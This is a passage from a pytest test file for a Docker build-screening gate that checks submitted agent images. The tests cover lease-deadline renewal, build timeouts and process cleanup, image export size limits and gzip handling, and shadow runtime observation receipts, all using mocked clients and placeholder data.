"""Stable-core tests for bounded artifact, build, health, and teardown behavior."""

from __future__ import annotations

import asyncio
import gzip
import hashlib
import io
import json
import logging
import os
import sys
import tarfile
import tempfile
from collections.abc import Callable
from pathlib import Path
from typing import Any
from uuid import UUID, uuid4

import httpx
import pytest

from ditto_screener import gate as gate_module
from ditto_screener.config import ScreenerConfig
from ditto_screener.errors import ScreenedImageUploadUnavailable
from ditto_screener.fake_gateway import measure_model_request
from ditto_screener.gate import (
    _MAX_ARCHIVE_MEMBERS,
    _MAX_SCREENED_IMAGE_BYTES,
    BuildGate,
    BuiltImageArtifact,
    LeaseDeadline,
    _detail_tail,
    _log_tail,
    _ScreenedImageExportError,
    _ScreenedImageTooLargeError,
    dockerfile_at_root,
    image_binding_advisory,
)
from ditto_screener.l2_review import L2RunResult, L2Usage, LayeredSourceReviewAgent
from ditto_screener.policy import (
    CORE_ONLY_MANIFEST,
    AgenticSourceReviewModule,
    BehavioralOracleModule,
    PolicyContext,
    PolicyEngine,
    PolicyEvidence,
    PolicyManifest,
    ReviewJournal,
    ScreeningDecision,
    ScreeningOutcome,
    SourceReviewObservation,
    core_decision,
)
from ditto_screener.runtime_verification import runtime_evidence_sha256
from ditto_screening_protocol import (
    SCREENING_POLICY_VERSION,
    ScoredRuntimeEvidenceLease,
)
from ditto_screening_protocol.reason_codes import ReasonCodeClass, reason_code_class

_AGENT = UUID("550e8400-e29b-41d4-a716-446655440000")
_ATTEMPT = UUID("7c5df3f9-3ea7-47ba-92d1-1bbcf4c5f300")
_MINER = "5DhaT8U7LVwnnJNUU8VL1XEipicatoaDVVq7cHo227gogVZm"


async def test_v13_shadow_runtime_observations_record_only_attempt_bound_digests(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    gate = _gate_with(make_config(), _ok_run([]), tarball=_valid_tar())
    calls = 0
    requests: list[tuple[str, dict[str, object]]] = []

    def gateway_count(_path: str) -> int:
        return calls

    async def request(
        _container: str, url: str, *, payload: dict[str, object], timeout: float
    ) -> tuple[int, str]:
        nonlocal calls
        assert timeout <= 20
        requests.append((url, payload))
        if url.endswith("/seed"):
            return 0, '{"pairs":1,"subjects":0,"links":0}'
        calls += 1
        return 0, '{"final_text":"private synthetic answer"}'

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    monkeypatch.setattr(gate_module, "_gateway_call_count", gateway_count)
    receipts: dict[str, str] = {}

    async def record(code: str, digest: str) -> None:
        receipts[code] = digest

    await gate._run_v13_runtime_observations(
        audit_runtime=gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        ),
        probe_container="gateway",
        attempt_id=_ATTEMPT,
        artifact_sha256="b" * 64,
        image_id="sha256:" + "a" * 64,
        bench_version=13,
        deadline=None,
        record=record,
        include_runs=True,
    )

    assert set(receipts) == {
        "health",
        "ordinary_model_run",
        "tool_selection_run",
        "seed_memory_run",
        "two_user_isolation",
    }
    assert all(len(digest) == 64 for digest in receipts.values())
    assert len(requests) == 7
    assert [url.rsplit("/", 1)[-1] for url, _ in requests] == [
        "run",
        "run",
        "seed",
        "run",
        "seed",
        "run",
        "run",
    ]
    assert requests[1][1]["tool_endpoint"]
    seeded_users = [
        payload["user_id"] for url, payload in requests if url.endswith("/seed")
    ]
    assert len(set(seeded_users)) == 2
    assert "private synthetic answer" not in repr(receipts)


async def test_v13_runtime_observation_stops_at_failed_seed(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    gate = _gate_with(make_config(), _ok_run([]), tarball=_valid_tar())
    calls = 0

    def gateway_count(_path: str) -> int:
        return calls

    async def request(
        _container: str, url: str, *, payload: dict[str, object], timeout: float
    ) -> tuple[int, str]:
        nonlocal calls
        assert payload and timeout > 0
        if url.endswith("/seed"):
            return 22, "HTTP 500: secret"  # no memory or isolation receipt
        calls += 1
        return 0, '{"final_text":"ok"}'

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    monkeypatch.setattr(gate_module, "_gateway_call_count", gateway_count)
    receipts: list[str] = []

    async def record(code: str, _digest: str) -> None:
        receipts.append(code)

    await gate._run_v13_runtime_observations(
        audit_runtime=gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        ),
        probe_container="gateway",
        attempt_id=_ATTEMPT,
        artifact_sha256="b" * 64,
        image_id="sha256:" + "a" * 64,
        bench_version=13,
        deadline=None,
        record=record,
        include_runs=True,
    )
    assert receipts == ["health", "ordinary_model_run", "tool_selection_run"]


async def test_v13_shadow_semantics_require_tool_and_user_specific_memory(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    caplog: pytest.LogCaptureFixture,
) -> None:
    gate = _gate_with(make_config(), _ok_run([]), tarball=_valid_tar())
    state_file = tmp_path / "model-called"
    (tmp_path / "semantic-events").write_text("")
    calls = 0
    memories: dict[str, str] = {}

    async def request(
        _container: str, url: str, *, payload: dict[str, object], timeout: float
    ) -> tuple[int, str]:
        nonlocal calls
        assert timeout > 0
        if url.endswith("/seed"):
            pairs = payload["pairs"]
            assert isinstance(pairs, list) and isinstance(pairs[0], dict)
            memories[str(payload["user_id"])] = str(pairs[0]["response"])
            return 0, '{"pairs":1,"subjects":0,"links":0}'
        calls += 1
        config = json.loads((tmp_path / "semantic-probe.json").read_text())
        events_file = tmp_path / "semantic-events"
        if config["kind"] == "ordinary":
            assert config["challenge_token"] in str(payload["user_input"])
            with events_file.open("a") as stream:
                stream.write(
                    json.dumps(
                        {"event": "challenge_seen", "probe_id": config["probe_id"]}
                    )
                    + "\n"
                )
        if config["kind"] == "memory":
            with events_file.open("a") as stream:
                for challenge in config["challenges"]:
                    if challenge["challenge_token"] in str(payload["user_input"]):
                        stream.write(
                            json.dumps(
                                {
                                    "event": "challenge_seen",
                                    "probe_id": challenge["probe_id"],
                                }
                            )
                            + "\n"
                        )
        if payload.get("tools"):
            with events_file.open("a") as stream:
                stream.write(
                    json.dumps(
                        {"event": "challenge_seen", "probe_id": config["probe_id"]}
                    )
                    + "\n"
                )
                stream.write(
                    json.dumps({"event": "emitted", "probe_id": config["probe_id"]})
                    + "\n"
                )
                stream.write(
                    json.dumps({"event": "executed", "probe_id": config["probe_id"]})
                    + "\n"
                )
            return 0, json.dumps({"answer": config["result"]})
        if "reference marker" in str(payload.get("user_input")):
            return 0, json.dumps({"answer": memories[str(payload["user_id"])]})
        return 0, json.dumps({"answer": config["response_token"]})

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    monkeypatch.setattr(gate_module, "_gateway_call_count", lambda _path: calls)
    receipts: dict[str, str] = {}

    async def record(code: str, digest: str) -> None:
        receipts[code] = digest

    with caplog.at_level(logging.INFO):
        await gate._run_v13_runtime_observations(
            audit_runtime=gate_module._AuditRuntime(
                harness_base="http://harness:8080",
                gateway_response_token="secret-a",
                oracle_answer="secret-b",
                gateway_state_file=str(state_file),
                tool_route="route",
                tool_key=b"key",
            ),
            probe_container="gateway",
            attempt_id=_ATTEMPT,
            artifact_sha256="b" * 64,
            image_id="sha256:" + "a" * 64,
            bench_version=13,
            deadline=None,
            record=record,
            include_runs=True,
        )

    decisions = [
        record.message
        for record in caplog.records
        if record.message.startswith("v13 shadow semantic")
    ]
    assert len(decisions) == 4
    assert all("status=pass" in message for message in decisions)
    assert len(receipts) == 5
    assert all(len(digest) == 64 for digest in receipts.values())
    assert all(marker not in repr(decisions) for marker in memories.values())


_HELD_FINDING = {
    "prompt_revision": "l3-sol-adversarial-critic-v3",
    "risk_level": "high",
    "confidence": 0.99,
    "categories": ["cross_user_access"],
    "evidence": [],
}


def _court_observation(adjudication: dict[str, object]) -> SourceReviewObservation:
    return SourceReviewObservation(
        ok=False,
        risk_level=None,
        finding_digest="b" * 64,
        categories=("cross_user_access",),
        failure_disposition="inconclusive",
        finding=_HELD_FINDING,
        adjudication=adjudication,
    )


class _FixedReviewer:
    def __init__(self, observation: SourceReviewObservation) -> None:
        self._observation = observation

    async def review(self, *_args: Any, **_kwargs: Any) -> SourceReviewObservation:
        return self._observation


def test_lease_deadline_offset_tracks_renewal() -> None:
    parent = LeaseDeadline(100.0)
    child = parent.offset(30)

    parent.renew(200.0)

    assert child.expires_at == 170
    assert float(child) == 170
    assert float(parent) == 200
    assert child < 171
    assert child > 169
    assert 200 - parent == 0
    assert child - 70 == 100
    assert 1 + child == 171
    assert isinstance(child, LeaseDeadline)


def test_nested_offset_delegates_renew() -> None:
    parent = LeaseDeadline(100.0)
    grandchild = parent.offset(30).offset(10)

    grandchild.renew(500.0)

    assert parent.expires_at == 540
    assert grandchild.expires_at == 500


async def test_held_image_deadline_follows_renewal(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 600)
    held = ScreeningDecision(
        outcome=ScreeningOutcome.QUARANTINE,
        detail="source review incomplete",
        manifest_digest="ab" * 32,
        evidence=(PolicyEvidence("adjudication", "source-review-adjudicated", "held"),),
        adjudication={"decision": "reject"},
        policy_version=13,
    )
    uploads: list[str] = []

    async def evaluate(*_args: Any, **_kwargs: Any) -> ScreeningDecision:
        # Leave the held-image export only a sliver past its 30s margin.
        lease.expires_at = loop.time() + gate_module._LEASE_MIN_STAGE_SECONDS + 30.2
        return held

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def export_image(
        image_id: str, *, image_ref: str, deadline: float | None
    ) -> BuiltImageArtifact:
        await asyncio.sleep(0.3)
        lease.renew(loop.time() + 600)
        assert gate._lease_remaining(deadline) == pytest.approx(570, abs=1)
        path = tmp_path / "held-image.tar"
        path.write_bytes(b"held image")
        return BuiltImageArtifact(
            path=str(path),
            sha256=hashlib.sha256(b"held image").hexdigest(),
            size_bytes=10,
            image_id=image_id,
            image_ref=image_ref,
        )

    async def publish_held(image: BuiltImageArtifact) -> None:
        uploads.append(image.sha256)

    gate._policy.evaluate = evaluate  # type: ignore[method-assign]
    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._export_image = export_image  # type: ignore[method-assign]
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            policy_version=13,
            deadline=lease,
            publish_image=lambda _image: asyncio.sleep(0),
            publish_held_image=publish_held,
        )

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert uploads == [hashlib.sha256(b"held image").hexdigest()]


@pytest.mark.parametrize("replay_probes", [False, True])
async def test_v13_shadow_observation_runs_only_after_policy_decision(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
    replay_probes: bool,
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(
        make_config(v13_runtime_receipts_mode="shadow"),
        _ok_run(),
        tarball=tarball,
    )
    events: list[str] = []
    original_evaluate = gate._policy.evaluate

    async def evaluate(*args: Any, **kwargs: Any) -> ScreeningDecision:
        events.append("policy")
        return await original_evaluate(*args, **kwargs)

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def observe(*_args: Any, **kwargs: Any) -> None:
        events.append(f"shadow:{kwargs['include_runs']}")

    async def export_image(
        image_id: str, *, image_ref: str, deadline: float | None
    ) -> BuiltImageArtifact:
        assert deadline is None
        events.append("export")
        path = tmp_path / "image.tar"
        path.write_bytes(b"image")
        return BuiltImageArtifact(
            path=str(path),
            sha256=hashlib.sha256(b"image").hexdigest(),
            size_bytes=5,
            image_id=image_id,
            image_ref=image_ref,
        )

    async def publish_image(_image: BuiltImageArtifact) -> None:
        events.append("publish")

    gate._policy.evaluate = evaluate  # type: ignore[method-assign]
    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._run_v13_runtime_observations = observe  # type: ignore[method-assign]
    gate._export_image = export_image  # type: ignore[method-assign]

    async with gate._client:
        decision = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            build_only=True,
            replay_runtime_probes=replay_probes,
            policy_version=13,
            publish_image=publish_image,
            record_runtime_verification=lambda _code, _digest: asyncio.sleep(0),
        )

    assert decision.outcome == ScreeningOutcome.PASS
    assert events == ["policy", "export", "publish", f"shadow:{replay_probes}"]


async def test_v13_shadow_timeout_does_not_change_decision(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(
        make_config(v13_runtime_receipts_mode="shadow"),
        _ok_run(),
        tarball=tarball,
    )
    events: list[str] = []

    async def run_and_probe(*_args: Any, **_kwargs: Any) -> tuple[Any, Any]:
        return gate_module._StageResult(True, ""), gate_module._AuditRuntime(
            harness_base="http://harness:8080",
            gateway_response_token="secret-a",
            oracle_answer="secret-b",
            gateway_state_file="/state/model-called",
            tool_route="route",
            tool_key=b"key",
        )

    async def observe(*_args: Any, **_kwargs: Any) -> None:
        events.append("started")
        try:
            await asyncio.sleep(1)
        finally:
            events.append("cancelled")

    gate._run_and_probe = run_and_probe  # type: ignore[method-assign]
    gate._run_v13_runtime_observations = observe  # type: ignore[method-assign]
    monkeypatch.setattr(gate, "_lease_remaining", lambda _deadline: 30.01)
    async with gate._client:
        decision = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=13,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            build_only=True,
            policy_version=13,
            deadline=asyncio.get_running_loop().time() + 120,
            record_runtime_verification=lambda _code, _digest: asyncio.sleep(0),
        )

    assert decision.outcome == ScreeningOutcome.PASS
    assert events == ["started", "cancelled"]


def test_runtime_receipt_rejects_unbound_evidence() -> None:
    with pytest.raises(ValueError, match="invalid image ID"):
        runtime_evidence_sha256(
            check_code="health",
            artifact_sha256="b" * 64,
            image_id="a" * 64,
            request_sha256s=[],
            response_sha256s=[],
            broker_calls=0,
        )


_URL = "https://storage.test/agent.tar.gz"


def _make_tar(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def _oci_image_save_archive(
    *, repo_tags: list[str] | None = None, layer: bytes | None = None
) -> tuple[bytes, str, bytes]:
    if layer is None:
        layer = _make_tar({"app/ready.txt": b"ready\n"})
    compressed_layer = gzip.compress(layer, mtime=0)
    diff_id = "sha256:" + hashlib.sha256(layer).hexdigest()
    config = json.dumps(
        {
            "architecture": "amd64",
            "os": "linux",
            "rootfs": {"type": "layers", "diff_ids": [diff_id]},
        },
        separators=(",", ":"),
    ).encode()
    config_hex = hashlib.sha256(config).hexdigest()
    layer_hex = hashlib.sha256(compressed_layer).hexdigest()
    manifest = json.dumps(
        [
            {
                "Config": f"blobs/sha256/{config_hex}",
                "RepoTags": repo_tags,
                "Layers": [f"blobs/sha256/{layer_hex}"],
            }
        ],
        separators=(",", ":"),
    ).encode()
    archive = io.BytesIO()
    with tarfile.open(fileobj=archive, mode="w:") as tar:
        for name, payload in (
            ("manifest.json", manifest),
            (f"blobs/sha256/{config_hex}", config),
            (f"blobs/sha256/{layer_hex}", compressed_layer),
        ):
            info = tarfile.TarInfo(name)
            info.size = len(payload)
            tar.addfile(info, io.BytesIO(payload))
    return archive.getvalue(), f"sha256:{config_hex}", layer


def _valid_tar(**overrides: bytes) -> bytes:
    files = {
        "Dockerfile": b"FROM scratch\n",
        "Cargo.toml": b'[package]\nname = "agent"\nversion = "0.1.0"\n',
        "src/main.rs": b"fn main() {}\n",
    }
    files.update(overrides)
    return _make_tar(files)


def _gate_with(
    config: ScreenerConfig,
    run_stub: Callable[..., Any],
    *,
    tarball: bytes,
) -> BuildGate:
    def artifact(request: httpx.Request) -> httpx.Response:
        assert request.url == httpx.URL(_URL)
        return httpx.Response(200, content=tarball)

    client = httpx.AsyncClient(transport=httpx.MockTransport(artifact))
    gate = BuildGate(
        config,
        client,
        policy=PolicyEngine(CORE_ONLY_MANIFEST),
        journal=ReviewJournal(None),
    )
    gate._run = run_stub  # type: ignore[method-assign]
    return gate


def _ok_run(calls: list[list[str]] | None = None) -> Callable[..., Any]:
    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if calls is not None:
            calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        return 0, ""

    return run


def _write_iidfile(args: list[str]) -> None:
    """Emulate Docker BuildKit's immutable image-id output in unit tests."""
    Path(args[args.index("--iidfile") + 1]).write_text("sha256:" + "34" * 32)


async def _screen(  # type: ignore[no-untyped-def]
    gate: BuildGate,
    sha256: str,
    *,
    progress=None,
    build_only=False,
    policy_only=False,
    policy_version=SCREENING_POLICY_VERSION,
    record_archive_verification=None,
    execution_namespace=None,
    deadline=None,
):
    return await gate.screen(
        agent_id=_AGENT,
        attempt_id=_ATTEMPT,
        bench_version=12,
        miner_hotkey=_MINER,
        sha256=sha256,
        download_url=_URL,
        progress=progress,
        build_only=build_only,
        policy_only=policy_only,
        policy_version=policy_version,
        record_archive_verification=record_archive_verification,
        execution_namespace=execution_namespace,
        deadline=deadline,
    )


async def test_timed_out_docker_process_may_exit_before_kill(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    class ExitedProcess:
        returncode = 1

        async def communicate(self) -> tuple[bytes, None]:
            raise TimeoutError

        def kill(self) -> None:
            raise ProcessLookupError

        async def wait(self) -> int:
            return 1

    async def create_process(*_args: object, **_kwargs: object) -> ExitedProcess:
        return ExitedProcess()

    monkeypatch.setattr(asyncio, "create_subprocess_exec", create_process)
    async with httpx.AsyncClient() as client:
        gate = BuildGate(
            make_config(),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        code, output = await gate._run(["info"], timeout=0.01)

    assert code == 124
    assert output == "[timeout after 0.01s]"


@pytest.mark.parametrize(
    ("lease_seconds", "cap_seconds", "renew", "outcome", "reason_code"),
    [
        (0.15, 2.0, True, ScreeningOutcome.PASS, None),
        (
            0.10,
            2.0,
            False,
            ScreeningOutcome.RETRYABLE_INFRA,
            "docker-build-infrastructure",
        ),
        (
            0.15,
            0.10,
            True,
            ScreeningOutcome.DETERMINISTIC_REJECT,
            "docker-build-timeout",
        ),
    ],
)
async def test_running_build_observes_lease_renewal_and_absolute_cap(
    make_config: Callable[..., ScreenerConfig],
    lease_seconds: float,
    cap_seconds: float,
    renew: bool,
    outcome: ScreeningOutcome,
    reason_code: str | None,
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(
        make_config(docker_bin=sys.executable, build_timeout_seconds=cap_seconds),
        _ok_run(),
        tarball=tarball,
    )
    ok_run = _ok_run()
    loop = asyncio.get_running_loop()
    deadline = LeaseDeadline(loop.time() + 60)
    original_expiry = deadline.expires_at
    build_started = asyncio.Event()

    async def run(args: list[str], **kwargs: Any) -> tuple[int, str]:
        nonlocal original_expiry
        if args[:2] != ["buildx", "build"]:
            return await ok_run(args, **kwargs)
        assert kwargs["timeout"] == cap_seconds
        assert kwargs["deadline"] is deadline
        # Exhaust the short test lease only after ordinary preflight checks.
        deadline.expires_at = loop.time() + lease_seconds
        original_expiry = deadline.expires_at
        build_started.set()
        code, output = await BuildGate._run(
            gate,
            ["-c", "import time; time.sleep(0.3); print('built')"],
            timeout=kwargs["timeout"],
            deadline=kwargs["deadline"],
        )
        if code == 0:
            _write_iidfile(args)
        return code, output

    async def renew_lease() -> None:
        await build_started.wait()
        await asyncio.sleep(0.03)
        deadline.renew(loop.time() + 60)

    gate._run = run  # type: ignore[method-assign]
    renewal = asyncio.create_task(renew_lease()) if renew else None
    try:
        async with gate._client:
            result = await asyncio.wait_for(
                _screen(
                    gate,
                    hashlib.sha256(tarball).hexdigest(),
                    build_only=True,
                    deadline=deadline,
                ),
                timeout=3,
            )
    finally:
        if renewal is not None:
            renewal.cancel()
            await asyncio.gather(renewal, return_exceptions=True)
    assert result.outcome == outcome
    if reason_code is not None:
        assert result.evidence[-1].code == reason_code
    else:
        assert loop.time() > original_expiry
    if outcome == ScreeningOutcome.RETRYABLE_INFRA:
        assert "lease expired during build" in result.detail


async def test_cancelled_docker_command_is_killed_and_reaped(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    processes: list[asyncio.subprocess.Process] = []
    started = asyncio.Event()
    create_process = asyncio.create_subprocess_exec

    async def capture_process(*args: Any, **kwargs: Any) -> asyncio.subprocess.Process:
        process = await create_process(*args, **kwargs)
        processes.append(process)
        started.set()
        return process

    monkeypatch.setattr(asyncio, "create_subprocess_exec", capture_process)
    async with httpx.AsyncClient() as client:
        gate = BuildGate(
            make_config(docker_bin=sys.executable),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        task = asyncio.create_task(
            gate._run(
                ["-c", "import time; time.sleep(10)"],
                timeout=20,
                deadline=LeaseDeadline(asyncio.get_running_loop().time() + 20),
            )
        )
        await asyncio.wait_for(started.wait(), timeout=2)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await asyncio.wait_for(task, timeout=2)
    assert len(processes) == 1
    assert processes[0].returncode is not None


@pytest.mark.parametrize("marker", ["[lease expired after 1s]", "[timeout after 1s]"])
async def test_docker_output_cannot_forge_a_timeout(
    make_config: Callable[..., ScreenerConfig], marker: str
) -> None:
    async with httpx.AsyncClient() as client:
        gate = BuildGate(
            make_config(docker_bin=sys.executable),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        code, output = await gate._run(
            ["-c", f"import sys; print({marker!r}); sys.exit(124)"], timeout=2
        )
    assert code == 124
    assert output.startswith("Docker command output:")


def test_root_and_log_helpers() -> None:
    assert dockerfile_at_root(["Dockerfile", "src/lib.rs"])
    assert dockerfile_at_root(["./Dockerfile", "Cargo.toml"])
    assert not dockerfile_at_root(["sub/Dockerfile"])
    assert _log_tail("  hi  ") == "hi"
    assert len(_detail_tail("x" * 5000)) == 3900


def _rustc_failure(source_line: str) -> str:
    return (
        "#12 [builder 5/6] RUN cargo build --release --locked\n"
        "#12 43.02 error[E0308]: mismatched types\n"
        "#12 43.02    --> src/relay.rs:88:24\n"
        "#12 43.02     |\n"
        f"#12 43.02 88  |         {source_line}\n"
        "#12 43.02     |                       ^^^^ expected `RelayError`\n"
        "#12 43.05 error: could not compile `dittobench-miner` due to 1 "
        "previous error\n"
        '#12 ERROR: process "/bin/sh -c cargo build --release --locked" did '
        "not complete successfully: exit code: 101\n"
        "------\n"
        " > [builder 5/6] RUN cargo build --release --locked:\n"
        f"43.02 88  |         {source_line}\n"
        "------\n"
        "Dockerfile:14\n"
        "--------------------\n"
        "  14 | >>> RUN cargo build --release --locked\n"
        "--------------------\n"
        'ERROR: failed to solve: process "/bin/sh -c cargo build --release '
        '--locked" did not complete successfully: exit code: 101'
    )


async def test_export_image_strips_attempt_scoped_remote_tag(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A remote builder tag is transport metadata, never scorer authority."""
    attempt_tag = f"ditto-screen/{_AGENT}-{_ATTEMPT}:latest"
    archive, config_id, _ = _oci_image_save_archive(repo_tags=[attempt_tag])
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(archive)
            return 0, ""
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        raise AssertionError(args)

    gate._run = run  # type: ignore[method-assign]
    exported = await gate._export_image(
        "sha256:" + "34" * 32,
        image_ref=f"ditto-screen/{_AGENT}:latest",
        deadline=None,
    )
    try:
        assert exported.image_id == config_id
        with tarfile.open(exported.path, mode="r:gz") as portable:
            manifest = json.load(portable.extractfile("manifest.json"))
        assert manifest[0]["RepoTags"] is None
    finally:
        os.unlink(exported.path)


async def test_export_gzips_the_archive_and_readers_accept_both_forms(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    # A real image layer is a plain tar once its own compression is removed.
    archive, config_id, layer = _oci_image_save_archive(
        layer=gzip.decompress(_make_tar({"app/ready.txt": b"ready\n"}))
    )
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(archive)
            return 0, ""
        return 0, str(len(archive))

    gate._run = run  # type: ignore[method-assign]
    stored: list[bytes] = []
    for _ in range(2):
        exported = await gate._export_image(
            "sha256:" + "34" * 32,
            image_ref=f"ditto-screen/{_AGENT}:latest",
            deadline=None,
        )
        try:
            stored.append(Path(exported.path).read_bytes())
        finally:
            os.unlink(exported.path)
    # The digest and size pin the stored gzip, and equal images stay equal.
    assert stored[0][:2] == b"\x1f\x8b"
    assert stored[0] == stored[1]
    assert exported.sha256 == hashlib.sha256(stored[0]).hexdigest()
    assert exported.size_bytes == len(stored[0])
    assert exported.image_id == config_id

    # The replay check and the conversation runtime read stored images, which
    # are gzip from now on and plain tars before.
    for name, body in {
        "gzip": stored[0],
        "plain": gzip.decompress(stored[0]),
    }.items():
        path = tmp_path / name
        path.write_bytes(body)
        assert BuildGate._replay_image_config_matches(str(path), config_id)
        rebuilt = tmp_path / f"{name}.portable"
        image = BuildGate._portable_image_archive(
            str(path), str(rebuilt), deadline=None
        )
        assert image.image_id == config_id
        with tarfile.open(rebuilt, mode="r:") as portable:
            manifest = json.load(portable.extractfile("manifest.json"))
            assert portable.extractfile(manifest[0]["Layers"][0]).read() == layer

    truncated = tmp_path / "truncated"
    truncated.write_bytes(stored[0][: len(stored[0]) // 2])
    assert not BuildGate._replay_image_config_matches(str(truncated), config_id)
    with pytest.raises(_ScreenedImageExportError):
        BuildGate._portable_image_archive(
            str(truncated), str(tmp_path / "out"), deadline=None
        )


async def test_export_rejects_oversize_before_save(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    image_id = "sha256:" + "34" * 32
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        assert args[:3] == ["image", "inspect", "--format"]
        return 0, str(_MAX_SCREENED_IMAGE_BYTES + 1)

    gate._run = run  # type: ignore[method-assign]
    with pytest.raises(_ScreenedImageTooLargeError, match="exceeds"):
        await gate._export_image(
            image_id,
            image_ref=f"ditto-screen/{_AGENT}:latest",
            deadline=None,
        )
    assert not any(call[:2] == ["image", "save"] for call in calls)


async def test_export_failure_removes_partial_archive(
    make_config: Callable[..., ScreenerConfig], monkeypatch: Any, tmp_path: Path
) -> None:
    image_id = "sha256:" + "34" * 32
    partial = tmp_path / "partial.tar"
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    real_mkstemp = tempfile.mkstemp

    def mkstemp(*args: Any, **kwargs: Any) -> tuple[int, str]:
        if kwargs.get("prefix") == "ditto-screened-image-":
            fd = os.open(partial, os.O_CREAT | os.O_TRUNC | os.O_RDWR, 0o600)
            return fd, str(partial)
        return real_mkstemp(*args, **kwargs)

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, "1"
        if args[:3] == ["image", "save", "--output"]:
            partial.write_bytes(b"partial")
            return 1, "no space left on device"
        raise AssertionError(args)

    monkeypatch.setattr(tempfile, "mkstemp", mkstemp)
    gate._run = run  # type: ignore[method-assign]
    with pytest.raises(_ScreenedImageExportError, match="no space left"):
        await gate._export_image(
            image_id,
            image_ref=f"ditto-screen/{_AGENT}:latest",
            deadline=None,
        )
    assert not partial.exists()


async def test_publish_failure_demotes_pass_with_dedicated_reason(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    saved_archive, _, _ = _oci_image_save_archive()

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
